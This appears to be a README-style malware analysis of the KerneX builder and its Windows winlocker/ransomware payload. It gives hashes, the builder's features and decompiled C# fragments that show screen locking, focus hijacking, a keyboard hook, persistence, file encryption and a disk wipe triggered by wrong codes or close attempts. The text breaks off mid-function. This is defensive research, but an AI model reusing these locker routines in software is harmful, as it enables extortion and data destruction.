# Introduction

If you're reading this, there's a good chance you're here for one of two reasons.

First, you're interested in malware analysis and reverse engineering. Or, perhaps, you've found yourself dealing with the unfortunate consequences of file encryption.

Either way, you're welcome here. Feel free to explore this repository and dig into whatever you find interesting. Hopefully, you'll find what you're looking for.

## Table of Contents

- [Introduction](#introduction)
  - [The Backstory](#the-backstory)
  - [General Information KerneX builder](#general-information-kernex-builder)
    - [Builder Interface](#builder-interface)
    - [Builder Functionality](#builder-functionality)
    - [Initial Assumptions](#initial-assumptions)
  - [Winlocker_built.exe](#winlocker_builtexe)
    - [General-Information](#general-information)
    - [The Video](#the-video)
    - [What Is the Video Doing Inside the Executable?](#what-is-the-video-doing-inside-the-executable)
    - [Source Code Analysis](#source-code-analysis)
    - [Function Overview](#function-overview)
    - [FormWinlocker](#formwinlocker)
      - [1.1 Constructor](#11-constructor)
      - [1.2 Staying on top, keeping focus](#12-staying-on-top-keeping-focus)
      - [1.3 Code check and attempt counters](#13-code-check-and-attempt-counters)
      - [1.4 Persistence and encryption launch](#14-persistence-and-encryption-launch)
      - [1.5 What gets skipped](#15-what-gets-skipped)
      - [1.6 Unlock and uninstall](#16-unlock-and-uninstall)
    - [2. `VideoBackgroundForm` (was `29ABA196`) - background video window](#2-videobackgroundform-was-29aba196---background-video-window)
    - [3. `VictimIdentity` (was `1DAEE91E`) - victim ID and unlock code](#3-victimidentity-was-1daee91e---victim-id-and-unlock-code)
      - [3.1 ID lookup order](#31-id-lookup-order)
      - [3.2 Hardware string](#32-hardware-string)
      - [3.3 Unlock code](#33-unlock-code)
    - [4. `FileCipher` (was `86A28B34`) - file cipher](#4-filecipher-was-86a28b34---file-cipher)
    - [5. `Persistence` (was `8618DB89`) - install and removal of autoruns](#5-persistence-was-8618db89---install-and-removal-of-autoruns)
      - [5.1 File drops](#51-file-drops)
      - [5.2 Autoruns](#52-autoruns)
      - [5.3 Removal (used after a correct unlock)](#53-removal-used-after-a-correct-unlock)
      - [5.4 Remnants of older builds (also removed)](#54-remnants-of-older-builds-also-removed)
    - [6. `CountdownTimer` (was `E6BEA1B3`) - 24-hour countdown](#6-countdowntimer-was-e6bea1b3---24-hour-countdown)
    - [7. `Punishment` (was `65842B2D`) - disk wipe then forced crash](#7-punishment-was-65842b2d---disk-wipe-then-forced-crash)
    - [8. `BuilderSettings` (was `A601ED00`) - builder settings](#8-buildersettings-was-a601ed00---builder-settings)
    - [9. `Localization` (was `7C8FFE37`) - Russian or English](#9-localization-was-7c8ffe37---russian-or-english)
    - [10. `KeyboardHook` (was `FF076310`) - low-level keyboard hook](#10-keyboardhook-was-ff076310---low-level-keyboard-hook)
    - [11. `DebuggerCheck` (was `990E86A5`) - debugger check](#11-debuggercheck-was-990e86a5---debugger-check)
- [IOCs](#iocs)
  - [File system](#file-system)
  - [Processes and mutex](#processes-and-mutex)
  - [Persistence](#persistence)
  - [Registry state](#registry-state)
  - [Encrypted-file artefacts](#encrypted-file-artefacts)
  - [Embedded resources and hard-coded strings](#embedded-resources-and-hard-coded-strings)
  - [Lock-screen strings](#lock-screen-strings)
  - [Operator and contact](#operator-and-contact)
  - [Behavioural indicators](#behavioural-indicators)
  - [Why Are You Still Reading This?](#why-are-you-still-reading-this)
- [kernx_tool.py - KernX unlock-code generator and file decryptor](#kernx_toolpy---kernx-unlock-code-generator-and-file-decryptor)
  - [Installation](#installation)
    - [Kali / Debian / Ubuntu](#kali--debian--ubuntu)
    - [Windows](#windows)
    - [macOS](#macos)
  - [What you need before you start: the ID](#what-you-need-before-you-start-the-id)
  - [Usage](#usage)
    - [Options](#options)
    - [1. Unlock code (`code`)](#1-unlock-code-code)
    - [2. Find encrypted files (`scan`)](#2-find-encrypted-files-scan)
    - [3. Decrypt a folder or mounted volume](#3-decrypt-a-folder-or-mounted-volume)
    - [4. Decrypt straight from a disk image](#4-decrypt-straight-from-a-disk-image)
  - [Which images it accepts](#which-images-it-accepts)
  - [What the tool does and does not do](#what-the-tool-does-and-does-not-do)
  - [Limitations](#limitations)
- [Final Thoughts](#final-thoughts)
  - [1. Cryptography](#1-cryptography)
  - [2. Disk Wiping](#2-disk-wiping)
  - [3. Detection](#3-detection)

## The Backstory

Let's talk a little about how this all started. Why does this repository even exist?

Well, some time ago, I received an interesting offer: investigate a particular piece of software and figure out what it actually does.

According to some claims, this software was a builder capable of generating payloads that exploited a vulnerability in Telegram, allegedly leading to remote code execution (RCE) without any user interaction.

At the time, I wasn't entirely sure what to make of those claims. Were they real? Was there an actual vulnerability involved, or was it just another piece of software surrounded by exaggerated marketing claims?

Who knows? You never know until you take a closer look.

And that's exactly where this journey began.

## General Information KerneX builder

**File hashes:**

| Algorithm | Hash |
|---|---|
| MD5 | `ce9f94ac9b18ed48a2164fdbfb2d7585` |
| SHA1 | `141672b9cdc1aece9df4045b2c9b37af2755fe03` |
| SHA256 | `6a8557884b1486e47cde81b5c9493e2e5205d2955aa039a0c4b03172ea4a2498` |

The builder is written in C# and targets the .NET platform. It is also protected using VMProtect (Figure 1).

Seeing a commercial software protection being used in malware development is somewhat unusual, but it certainly isn't unheard of. VMProtect is a capable protection solution to avoid annoying reverse engineers. However, I have a strong suspicion that the developers weren't particularly interested in paying for a legitimate license.

Let's be honest: would you spend four handred on software for a projection that doesn't guarantee you a bag of cash in return, especially when you can potentially get it for free? I have my doubts.

<p align="center">
<img width="719" height="522" alt="Screenshot_252" src="https://github.com/user-attachments/assets/2cb77468-e6a8-4277-9ca5-6eb2729d4415" />
</p>
<p align="center">
  Figure 1
</p>

### Builder Interface

Figure 2 shows the builder's graphical interface. Even at this early stage, we can identify several potential IOCs and attribution leads, including the Telegram usernames `@AntiBurzui` and `@Kernx_lab`.

I can understand why a developer might leave their team's name somewhere in the application. Perhaps they want recognition, or simply want to make their software identifiable. That's not particularly surprising.

However, things get more interesting when you look at the username provided as a dummy example in one of the input fields.

Whether it belongs to the developer or someone associated with the project is another question. What matters is that an actual Telegram username was left in the application, and it was still valid at the time this analysis was written.

From an operational security perspective, this is a rather questionable decision. When developing and distributing malware-building tools, leaving potentially traceable information in the application is hardly a good practice.

Of course, a username alone doesn't establish the identity of the person behind it. It may not even lead directly to the developer. Nevertheless, leaving such traces is comparable to hardcoding API tokens or other sensitive information directly into source code: an unnecessary exposure that could have been avoided.

### Builder Functionality

The builder consists of several separate windows, each responsible for a different part of the configuration process.

**1. Contact**

This window allows the operator to specify a Telegram username and messenger information that will be used as a communication channel for the victim.

In other words, the malware operator can provide contact details through which the victim is expected to communicate.

**2. Build**

A relatively straightforward section. The operator specifies the output file path where the generated payload will be saved.

**3. Code Generation**

Now, this is where things get considerably more interesting.

This functionality appears to be related to victim identification and the subsequent decryption of the victim's encrypted files. The generated code is likely an important part of the overall process, although its exact purpose and implementation require further examination.

At this point, you can probably start guessing what this software is actually designed to do. But let's not jump ahead. We'll get to the encryption mechanism, decryption process, and actual payload functionality later.

<p align="center">
<img width="749" height="496" alt="Screenshot_251" src="https://github.com/user-attachments/assets/f458214e-a920-4058-a76f-1b8bf7442d71" />
</p>
<p align="center">
  Figure 2
</p>

### Initial Assumptions

Looking at the interface and available functionality, it already becomes difficult to associate this software with a supposed zero-day exploitation tool.

There is nothing immediately suggesting that this is a sophisticated vulnerability exploitation framework designed to achieve zero-click RCE through Telegram.

Instead, the available functionality points towards something rather different.

However, appearances can be misleading. The builder's interface doesn't necessarily reveal everything happening under the hood. Could some exploitation functionality still be hidden somewhere inside?

Who knows? At this stage of the investigation, that was still an open question.

## Winlocker_built.exe

### General-Information

**File hashes:**

| Algorithm | Hash |
|---|---|
| MD5 | `4921e37368e6b76a8fee4be1c4de2e3f` |
| SHA1 | `7478dbef1aacfd0a025581ee208c61ff7421ddba` |
| SHA256 | `5b2a80d5e26c283b9a298ab45fd43305bd5e73a8fb1f17d85e57e6f6fcbdf889` |

Here it comes — the interesting part.

To be honest, I wasn't particularly interested in the builder itself. What I really wanted to get my hands on was the generated payload.

As you can see, the payload is written in the same programming language as the builder and uses the same protection software to make reverse engineering more difficult.

But there's something else that might catch your attention. What is an MP4 file doing inside a PE32 executable? Just sitting there? Taking up space? Well, not quite (Figure 3).

<p align="center">
<img width="720" height="522" alt="Screenshot_254" src="https://github.com/user-attachments/assets/f560d439-678f-4787-aefd-4f711363a772" />
</p>
<p align="center">
  Figure 3
</p>

While examining the executable in a hex editor, I searched for the MP4 `ftyp` box signature:

`00 00 00 18 66 74 79 70 6D 70 34 32`

The search led me to offset `0x001C7200`, which turned out to be the starting point of the embedded MP4 file (Figure 4). From there, extracting the video was straightforward.

<p align="center">
<img width="513" height="326" alt="Screenshot_253" src="https://github.com/user-attachments/assets/549c86c4-f5ae-403a-8b07-b0223bc7ffbf" />
</p>
<p align="center">
  Figure 4
</p>

### The Video

Well, you might want to prepare yourself for what's coming. Brace yourself for some terrifying nightmare fuel — the video!

Nah, just kidding. Relax.

What were you expecting? Some disturbing snuff film from obscure corners of the internet, accompanied by unsettling music and a VHS filter? Or perhaps a video recorded by a couple of friends using a potato instead of a camera?

Well, it doesn't really matter, because it's neither. The video isn't scary at all. In fact, it's hilarious. I spent all ten minutes laughing at this masterpiece.

The plot is simple: some guy wanders around a creepy house in the dark, trying to find his granny. Eventually, he finds her. Dead? Alive? Honestly, I have no idea. At least she's still in one piece (Figure 5).

<p align="center">
<img width="922" height="511" alt="Screenshot_255" src="https://github.com/user-attachments/assets/b925d224-62fb-4657-bbd8-f09ec537bd41" />
</p>
<p align="center">
  Figure 5
</p>

### What Is the Video Doing Inside the Executable?

Let's get back to the analysis. What is the purpose of embedding this video inside the executable in the first place?

The video is apparently intended to be played in the background while the victim's computer is locked.

That's stupid, but it might actually work.

The idea is to create psychological pressure and push the victim into accepting whatever deal the threat actors are offering. It's a simple social-engineering technique that exploits one of the most basic human emotions: fear.

Greed, curiosity, pity, lust, fear — there are plenty of ways to manipulate people. In this particular case, fear seems to be the weapon of choice.

At this point, I started thinking that I might be dealing with nothing more than scareware. But something didn't quite add up.

Why would someone use this malware in the wild if all it did was scare the victim? Scareware might be enough to prank a friend, mess with a school computer, or cause a few minutes of panic. But as a criminal operation? Where's the profit?

And that's where things started getting much more interesting.

Further analysis would eventually put everything into perspective.

### Source Code Analysis

From this point on, we enter the boring part of this malware overview: code analysis. Let's take a deep dive into its functionality and figure out what this Pokémon actually is.

As mentioned earlier, the executable is protected using VMProtect, and that becomes painfully obvious once you start looking at the decompiled code. As you can see in Figure 6, the decompilation output is an absolute mess.

<p align="center">
<img width="270" height="291" alt="Screenshot_256" src="https://github.com/user-attachments/assets/54421e3a-dcbd-4722-a433-1fb12898f1a5" />
</p>
<p align="center">
  Figure 6
</p>

VMProtect employs various protection techniques to make reverse engineering more difficult, including code obfuscation, control-flow transformations, and other mechanisms that complicate static analysis. In this particular case, the resulting code is cluttered with numerous meaningless functions, misleading names, and enough garbage to make you question your life choices.

And when I say numerous, I mean numerous. I literally had to scroll down from the very beginning 49 times just to get past all that garbage.

Don't ask me why I did that. I was trying to be funny.

After that, I nearly lost my mind. But don't worry — you won't have to suffer the same psychological damage just to understand what's going on inside this thing. I'll walk you through this coding hell and try to make sense of it.

### Function Overview

After going through the decompiled code and identifying the functions responsible for the malware's core functionality, I managed to separate several important components from the surrounding noise.

Here is a quick overview of what we're going to examine:

| Function | Description |
|---|---|
| `052B7089` | Main form |
| `29ABA196` | Video window |
| `1DAEE91E` | Victim ID and unlock code |
| `86A28B34` | Encryption mechanism |
| `8618DB89` | Persistence |
| `E6BEA1B3` | Countdown timer |
| `65842B2D` | Punishment mechanism |
| `A601ED00` | Builder configuration |
| `7C8FFE37` | Localization |
| `FF076310` | Keyboard hook |
| `990E86A5` | Anti-debugging check |

We'll start with the main form and gradually work our way through the functionality, examining how all these components interact and what role they play in the malware's overall behavior.

### FormWinlocker

This is the main form responsible for orchestrating the winlocker's initialization and core functionality. It creates the full-screen window, generates the victim ID and expected unlock code, initializes the cipher, starts persistence and encryption routines, handles submitted unlock codes, and controls both the punishment mechanism and the uninstall process.

To make the decompiled code easier to understand, I renamed functions and variables according to their observed logic and behavior. The snippets below use these reconstructed names rather than the original obfuscated identifiers.

#### 1.1 Constructor

**Video window initialization**

The video window is displayed unless a previous crash has been detected or the malware is running in Safe Mode. If the video window cannot be created, the main form falls back to a plain dark background (RGB: 7, 16, 19).

```csharp
try
{
    if (Program.PreviousCrashDetected)
    {
        Program.LogEvent("video skipped (previous crash)");
    }
    else if (this.isSafeMode)
    {
        Program.LogEvent("video skipped (safe mode)");
    }
    else
    {
        this.videoWindow = new VideoBackgroundForm();

        CallProxy.Targets[430 /*Form.Show*/](this.videoWindow);

        Program.LogProgress("video window shown");

        CallProxy.Targets[40](this, this.videoWindow);
    }
}
catch
{
    this.videoWindow = null;
}

if (this.videoWindow == null)
{
    CallProxy.Targets[270 /*TransparencyKey=*/](
        this,
        CallProxy.Targets[3 /*Color.Empty*/]()
    );

    CallProxy.Targets[210 /*BackColor=*/](
        this,
        CallProxy.Targets[323 /*Color.FromArgb*/](7, 16, 19)
    );
}
```

<p align="center">
<img width="1718" height="956" alt="Screenshot_250" src="https://github.com/user-attachments/assets/b6c2f760-a90f-4cd9-881e-cbdf0d260f1e" />
</p>
<p align="center">
  Figure 7
</p>

Do not freak out this is the vm machine... 

**Debugger check**

Immediately after the video window initialization, the malware performs a debugger check.

If a debugger is detected, an event is logged and the process terminates using `Environment.Exit(0)`.

An important detail here is the execution order: the debugger check happens after the video window has already been displayed. Furthermore, this check is only performed at this particular call site. A debugger attached later will not be detected by this check alone.

```csharp
if (DebuggerCheck.IsDebuggerAttached())
{
    Program.LogEvent("debugger attached — exit");

    CallProxy.Targets[407 /*Environment.Exit*/](0);
}
```

**Mutex initialization**

Next, the malware attempts to create a named global mutex:

```csharp
try
{
    FormWinlocker.sessionMutex =
        CallProxy.Targets[44 /*new Mutex*/](
            false,
            "Global\\WinHostSvc_Session"
        );
}
catch
{
}
```

The mutex is created with two arguments. The first argument is set to `false`, meaning the calling thread does not initially acquire ownership of the mutex.

Interestingly, the returned mutex object is stored, but its state is never checked here. There is no ownership check or `WaitOne()` call in this snippet.

Therefore, this does not establish a conventional single-instance execution guard. One possible explanation is that the mutex serves as a marker that other processes, potentially watchdog components (The file exists in the resources, but it has not been analysed), can check for. This is still an inference and needs to be verified by examining the other processes and their mutex-related operations.

**Victim ID, unlock code and cipher initialization**

Now we get to one of the most important parts of the constructor.

The malware generates a victim-specific identifier (you can see it in the figure 7 at the left bottom side), calculates the expected unlock code, and initializes the file cipher using that identifier.

```csharp
this.victimId = VictimIdentity.GetVictimId();

this.expectedUnlockCode =
    VictimIdentity.ComputeUnlockCode(this.victimId);

this.cipher = new FileCipher(this.victimId);
```

The generated victim ID is also displayed in the main window.

If the identifier contains at least eight characters, the interface displays only the first and last four characters, separated by a dash.

For shorter identifiers, the entire value is displayed.

```csharp
if (CallProxy.Targets[215 /*String.Length*/](this.victimId) >= 8)
{
    CallProxy.Targets[361 /*Text=*/](
        this.idLabel,
        CallProxy.Targets[7 /*Concat4*/](
            "ID: ",
            CallProxy.Targets[37 /*Substring*/](
                this.victimId, 0, 4
            ),
            "-",
            CallProxy.Targets[37 /*Substring*/](
                this.victimId, 4, 4
            )
        )
    );
}
else
{
    ControlShim.SetText(
        this.idLabel,
        CallProxy.Targets[2 /*Concat2*/](
            "ID: ",
            this.victimId
        )
    );
}
```

Notice that the same victim ID is passed to the `FileCipher` constructor. This is particularly interesting and will become more relevant when we examine the encryption and decryption mechanisms later.

**Countdown, keyboard hook and event registration**

The constructor then initializes the remaining interface functionality.

First, mouse event handlers are registered for the submit button. A new countdown timer is created, its text-change event is connected to the corresponding handler, and the timer is started with an argument of `24`.

```csharp
ControlShim.AddMouseEnterHandler(
    this.submitButton,
    CallProxy.Targets[179 /*new EventHandler*/](
        this,
        ldftn(OnSubmitButtonMouseEnter)
    )
);

CallProxy.Targets[290 /*MouseLeave+=*/](
    this.submitButton,
    CallProxy.Targets[179 /*new EventHandler*/](
        this,
        ldftn(OnSubmitButtonMouseLeave)
    )
);

this.countdown = new CountdownTimer();

this.countdown.TextChanged +=
    this.OnCountdownTextChanged;

this.countdown.Start(24);
```

Next, the malware attempts to install a keyboard hook. If installation fails, the exception message is written to the application log.

```csharp
try
{
    KeyboardHook.Install();
}
catch (Exception ex)
{
    Program.LogEvent(
        CallProxy.Targets[2 /*Concat2*/](
            "keyboard hook: ",
            CallProxy.Targets[228 /*Exception.Message*/](ex)
        )
    );
}
```

Finally, the main form enables key preview and registers handlers for keyboard and form events.

```csharp
FormShim.SetKeyPreview(this, true);

CallProxy.Targets[421 /*KeyDown+=*/](
    this,
    CallProxy.Targets[433 /*new KeyEventHandler*/](
        this,
        ldftn(OnFormKeyDown)
    )
);

CallProxy.Targets[205 /*KeyPress+=*/](
    this,
    CallProxy.Targets[225 /*new KeyPressEventHandler*/](
        this,
        ldftn(OnFormKeyPress)
    )
);

CallProxy.Targets[113 /*Shown+=*/](
    this,
    CallProxy.Targets[179 /*new EventHandler*/](
        this,
        ldftn(OnFormShown)
    )
);
```

### 1.2 Staying on top, keeping focus

Every 200 ms, and whenever the main form is activated,
`KeepVideoBehindForm()` checks that the video window is positioned
directly behind the main form in the Z-order. `GetWindow(hwnd, 2)` uses
`GW_HWNDNEXT`; the `SetWindowPos()` flags value `19` (`0x13`) combines
`SWP_NOSIZE`, `SWP_NOMOVE`, and `SWP_NOACTIVATE`:

``` csharp
private void KeepVideoBehindForm()  // was C9250AB1
{
    try
    {
        if (this.videoWindow != null && CallProxy.Targets[158 /*Visible*/](this.videoWindow) && CallProxy.Targets[159 /*Visible*/](this))
        {
            if (!IntPtrShim.Equals(FormWinlocker.GetWindow(ControlShim.GetHandle(this), 2U), CallProxy.Targets[238 /*Handle*/](this.videoWindow)))
            {
                FormWinlocker.SetWindowPos(ControlShim.GetHandle(this.videoWindow), CallProxy.Targets[237 /*Handle*/](this), 0, 0, 0, 0, 19U);
            }
        }
    }
    catch
    {
    }
}
```

`OnFormLoad()` centers the controls, registers the resize and activation
handlers, and starts two timers: a 200 ms timer for Z-order maintenance
and a 250 ms timer for focus enforcement:

``` csharp
private void OnFormLoad(object sender, EventArgs e)  // was 1F38853F
{
    this.CacheControlPositions();
    this.CenterControls();
    CallProxy.Targets[99 /*Resize+=*/](this, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnFormResize)));
    this.KeepVideoBehindForm();
    try
    {
        CallProxy.Targets[140](this);
    }
    catch
    {
    }
    object obj = CallProxy.Targets[221 /*new Timer*/]();
    TimerShim.SetInterval(obj, 200);
    this.zOrderTimer = obj;
    CallProxy.Targets[256 /*Timer.Tick+=*/](this.zOrderTimer, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnZOrderTimerTick)));
    CallProxy.Targets[452 /*Timer.Start*/](this.zOrderTimer);
    CallProxy.Targets[227 /*Activated+=*/](this, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnFormActivated)));
    object obj2 = CallProxy.Targets[221 /*new Timer*/]();
    TimerShim.SetInterval(obj2, 250);
    this.focusTimer = obj2;
    CallProxy.Targets[256 /*Timer.Tick+=*/](this.focusTimer, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnFocusTimerTick)));
    CallProxy.Targets[452 /*Timer.Start*/](this.focusTimer);
    try
    {
        CallProxy.Targets[18 /*ActiveControl=*/](this, this.codeTextBox);
    }
    catch
    {
    }
    this.EnsureInputFocus();
}
```

The focus routine attempts to return keyboard focus to the unlock-code
text box whenever the main form is active:

``` csharp
private void EnsureInputFocus()  // was 7C190689
{
    try
    {
        if (!this.isBusy && CallProxy.Targets[276 /*Enabled*/](this.codeTextBox) && CallProxy.Targets[192](this.codeTextBox) && CallProxy.Targets[193](this) && CallProxy.Targets[159 /*Visible*/](this))
        {
            if (FormShim.GetActiveForm() == this)
            {
                if (!ControlShim.IsFocused(this.codeTextBox))
                {
                    CallProxy.Targets[353 /*Focus*/](this.codeTextBox);
                }
            }
        }
    }
    catch
    {
    }
}
```

If the text box still does not have focus, `OnFormKeyPress()` processes
the keystrokes manually and appends ordinary characters to the text box.
This allows input to continue even when another control has taken focus:

``` csharp
private void OnFormKeyPress(object sender, KeyPressEventArgs e)  // was 3F3D4024
{
    if (this.isBusy || !CallProxy.Targets[276 /*Enabled*/](this.codeTextBox))
    {
        return;
    }
    if (ControlShim.IsFocused(this.codeTextBox))
    {
        return;
    }
    if (EventArgsShim.GetKeyChar(e) == '\b')
    {
        if (CallProxy.Targets[215 /*String.Length*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox)) > 0)
        {
            CallProxy.Targets[361 /*Text=*/](this.codeTextBox, CallProxy.Targets[37 /*Substring*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox), 0, CallProxy.Targets[215 /*String.Length*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox)) - 1));
        }
        TextBoxShim.SetSelectionStart(this.codeTextBox, CallProxy.Targets[215 /*String.Length*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox)));
        CallProxy.Targets[328 /*Handled=*/](e, true);
        return;
    }
    if (EventArgsShim.GetKeyChar(e) == '\r' || CallProxy.Targets[207 /*KeyChar*/](e) == '\n')
    {
        EventArgsShim.SetHandled(e, true);
        this.SubmitCode();
        return;
    }
    if (!CharShim.IsControl(EventArgsShim.GetKeyChar(e)))
    {
        TextBox textBox = this.codeTextBox;
        string currentText = TextBoxShim.GetText(textBox);
        char typedChar = CallProxy.Targets[207 /*KeyChar*/](e);
        ControlShim.SetText(textBox, StringShim.Concat(currentText, CallProxy.Targets[420 /*Char.ToString*/](ref typedChar)));
        CallProxy.Targets[313 /*SelectionStart=*/](this.codeTextBox, CallProxy.Targets[215 /*String.Length*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox)));
        CallProxy.Targets[328 /*Handled=*/](e, true);
    }
}
```

Each secondary monitor receives its own black, borderless, top-most
form. The closing handler prevents these forms from being closed until
`allowClose` is set. `ReleaseSecondaryMonitorsAndTimers()` sets that
flag, closes and disposes the secondary-monitor forms, and stops both
timers. Its caller was not present in the supplied code, so the
conditions that trigger this cleanup remain unknown:

``` csharp
private void CoverSecondaryMonitors()  // was CB2ABF0D
{
    foreach (Screen screen in CallProxy.Targets[32 /*Screen.AllScreens*/]())
    {
        if (!CallProxy.Targets[124 /*Screen.Primary*/](screen))
        {
            object monitorForm = CallProxy.Targets[169 /*new Form*/]();
            ControlShim.SetBackColor(monitorForm, CallProxy.Targets[59]());
            FormShim.SetStartPosition(monitorForm, FormStartPosition.Manual);
            Rectangle bounds = CallProxy.Targets[310 /*Screen.Bounds*/](screen);
            ControlShim.SetLocation(monitorForm, CallProxy.Targets[135 /*Rectangle.Location*/](ref bounds));
            bounds = CallProxy.Targets[310 /*Screen.Bounds*/](screen);
            ControlShim.SetSize(monitorForm, CallProxy.Targets[22 /*Rectangle.Size*/](ref bounds));
            FormShim.SetFormBorderStyle(monitorForm, FormBorderStyle.None);
            FormShim.SetShowInTaskbar(monitorForm, false);
            FormShim.SetTopMost(monitorForm, true);
            Form form = monitorForm;
            CallProxy.Targets[211 /*FormClosing+=*/](form, CallProxy.Targets[410 /*new FormClosingEventHandler*/](this, ldftn(OnSecondaryFormClosing)));
            this.secondaryMonitorForms.Add(form);
            CallProxy.Targets[430 /*Form.Show*/](form);
        }
    }
}
```

### 1.3 Code check and attempt counters

The comparison appears to be
`ToUpper(Trim(input)) == expectedUnlockCode` **\[inferred from the
`Trim` and `ToUpper` labels associated with `Targets[178]` and
`Targets[332]`\]**. This means the submitted code is compared without
regard to letter case:

``` csharp
private bool IsCodeCorrect()  // was 191434AA
{
    return CallProxy.Targets[56 /*String.Equals*/](CallProxy.Targets[332 /*ToUpper*/](CallProxy.Targets[178 /*Trim*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox))), this.expectedUnlockCode);
}
```

**Incorrect unlock code.** The counter increments before the decision is
made. The first two failures display the remaining-attempts message, the
third displays "last attempt used," and the **fourth** incorrect
submission triggers the wipe routine:

``` csharp
private void HandleWrongCode()  // was 93A18590
{
    this.wrongCodeCount++;
    if (this.wrongCodeCount < 3)
    {
        CallProxy.Targets[255 /*Console.Beep*/](800, 300);
        CallProxy.Targets[299 /*MessageBox.Show*/](Localization.WrongCodeMessage(3 - this.wrongCodeCount), Localization.TitleError, MessageBoxButtons.OK, MessageBoxIcon.Hand);
    }
    else if (this.wrongCodeCount == 3)
    {
        CallProxy.Targets[255 /*Console.Beep*/](1200, 400);
        CallProxy.Targets[299 /*MessageBox.Show*/](Localization.LastAttemptUsed, Localization.TitleFinal, MessageBoxButtons.OK, MessageBoxIcon.Exclamation);
    }
    else
    {
        Punishment.WipeDiskAndCrash();
    }
    TextBoxShim.Clear(this.codeTextBox);
    this.EnsureInputFocus();
}
```

**Attempts to close the form.** Only `CloseReason.UserClosing` is
intercepted. Consequently, this handler does not itself block Windows
shutdown or logoff. The first close attempt displays "Attempts left: 3"
and the second displays "One attempt left," but the **third** attempt
triggers the wipe routine. The displayed counter is therefore
misleading: the first message suggests three further attempts, while
only two additional attempts are possible. Immediately before the wipe
routine, the code invokes obfuscated helpers that appear to correspond
to `SystemSounds.<x>.Play()` **\[inferred\]**:

``` csharp
private void OnFormClosing(object sender, FormClosingEventArgs e)  // was 1A9A73AD
{
    if (CallProxy.Targets[95 /*CloseReason*/](e) != CloseReason.UserClosing)
    {
        return;
    }
    EventArgsShim.SetCancel(e, true);
    this.closeAttemptCount++;
    this.HandleCloseAttempt(this.closeAttemptCount);
}

// Token: 0x060000B5 RID: 181 RVA: 0x001729C4 File Offset: 0x00170DC4
private void HandleCloseAttempt(int attemptNumber)  // was FAA40622
{
    if (attemptNumber < 3)
    {
        if (attemptNumber < 2)
        {
            CallProxy.Targets[255 /*Console.Beep*/](1200, 250);
            CallProxy.Targets[299 /*MessageBox.Show*/](Localization.CloseWarning(4 - attemptNumber), Localization.TitleBlocked, MessageBoxButtons.OK, MessageBoxIcon.Exclamation);
        }
        else
        {
            ConsoleShim.Beep(3000, 500);
            CallProxy.Targets[299 /*MessageBox.Show*/](Localization.OneAttemptLeft, Localization.TitleWarning, MessageBoxButtons.OK, MessageBoxIcon.Exclamation);
        }
    }
    else
    {
        SystemSoundShim.Play(SystemSoundsShim.GetSound());
        Punishment.WipeDiskAndCrash();
    }
    this.EnsureInputFocus();
}
```

### 1.4 Persistence and encryption launch

`InstallPersistence()` performs the file-drop and autorun installation
routines described in Section 5:

``` csharp
private void InstallPersistence(bool isSafeMode)  // was 02B351BD
{
    try
    {
        Persistence.DropFiles();
    }
    catch
    {
    }
    try
    {
        this.backgroundComponent.Start();
    }
    catch
    {
    }
    try
    {
        if (isSafeMode)
        {
            Persistence.InstallSafeMode();
        }
        else
        {
            Persistence.InstallNormal();
        }
        Persistence.WriteRunOnce();
        Persistence.InstallSecondaryAutoruns();
    }
    catch
    {
    }
}
```

The following methods provide the persistence, encryption, and
decryption tasks to the asynchronous state machines. The encryption and
decryption operations are executed through a wrapper that temporarily
lowers the current thread's priority to `BelowNormal`:

``` csharp
// Token: 0x060000C7 RID: 199 RVA: 0x000025A7 File Offset: 0x000009A7
[CompilerGenerated]
private void PersistenceTask()  // was EA390AAD
{
    this.InstallPersistence(this.isSafeMode);
}

// Token: 0x060000C8 RID: 200 RVA: 0x0016C120 File Offset: 0x0016A520
[CompilerGenerated]
private void EncryptTask()  // was 90B5FAB1
{
    FormWinlocker.RunAtBelowNormalPriority(CallProxy.Targets[284 /*new Action*/](this, ldftn(EncryptAllFiles)));
}

// Token: 0x060000C9 RID: 201 RVA: 0x0016C14C File Offset: 0x0016A54C
[CompilerGenerated]
private void DecryptTask()  // was 078BF01C
{
    FormWinlocker.RunAtBelowNormalPriority(CallProxy.Targets[284 /*new Action*/](this, ldftn(DecryptAllFiles)));
}
```

``` csharp
private static void RunAtBelowNormalPriority(Action action)  // was DA365424
{
    ThreadPriority originalPriority = CallProxy.Targets[80 /*Thread.Priority*/](CallProxy.Targets[8 /*Thread.CurrentThread*/]());
    try
    {
        CallProxy.Targets[393 /*Thread.Priority=*/](CallProxy.Targets[8 /*Thread.CurrentThread*/](), ThreadPriority.BelowNormal);
        CallProxy.Targets[19 /*Action.Invoke*/](action);
    }
    finally
    {
        ThreadShim.SetPriority(ThreadShim.GetCurrentThread(), originalPriority);
    }
}
```

**Processing throttle.** The routine introduces a short pause after
every 32 processed files. The underlying call is believed to be
equivalent to `Thread.Sleep(1)` **\[inferred\]**:

``` csharp
private static void ThrottleEveryNFiles(int fileCount)  // was BDB0F39C
{
    if (fileCount % 32 != 0)
    {
        return;
    }
    ThreadShim.Sleep(1);
}
```

### 1.5 What gets skipped

`ShouldSkipPath()` returns `true` for paths that should be excluded from
encryption: files under `C:\ProgramData\Microsoft\Windows\WinHost\`, the
locker's own executable, the path stored in `Program.ExcludedPath`, and
files ending in `.wlkr.tmp`:

``` csharp
private static bool ShouldSkipPath(string path)  // was C40448B3
{
    try
    {
        string fullPath = CallProxy.Targets[453 /*Path.GetFullPath*/](path);
        ConcatProxy concat = CallProxy.Targets[2 /*Concat2*/];
        string installDir = CallProxy.Targets[453 /*Path.GetFullPath*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost");
        char separator = CallProxy.Targets[423 /*Path.DirectorySeparatorChar*/]();
        string installDirPrefix = concat(installDir, CallProxy.Targets[420 /*Char.ToString*/](ref separator));
        if (CallProxy.Targets[43 /*StartsWith*/](fullPath, installDirPrefix, StringComparison.OrdinalIgnoreCase))
        {
            return true;
        }
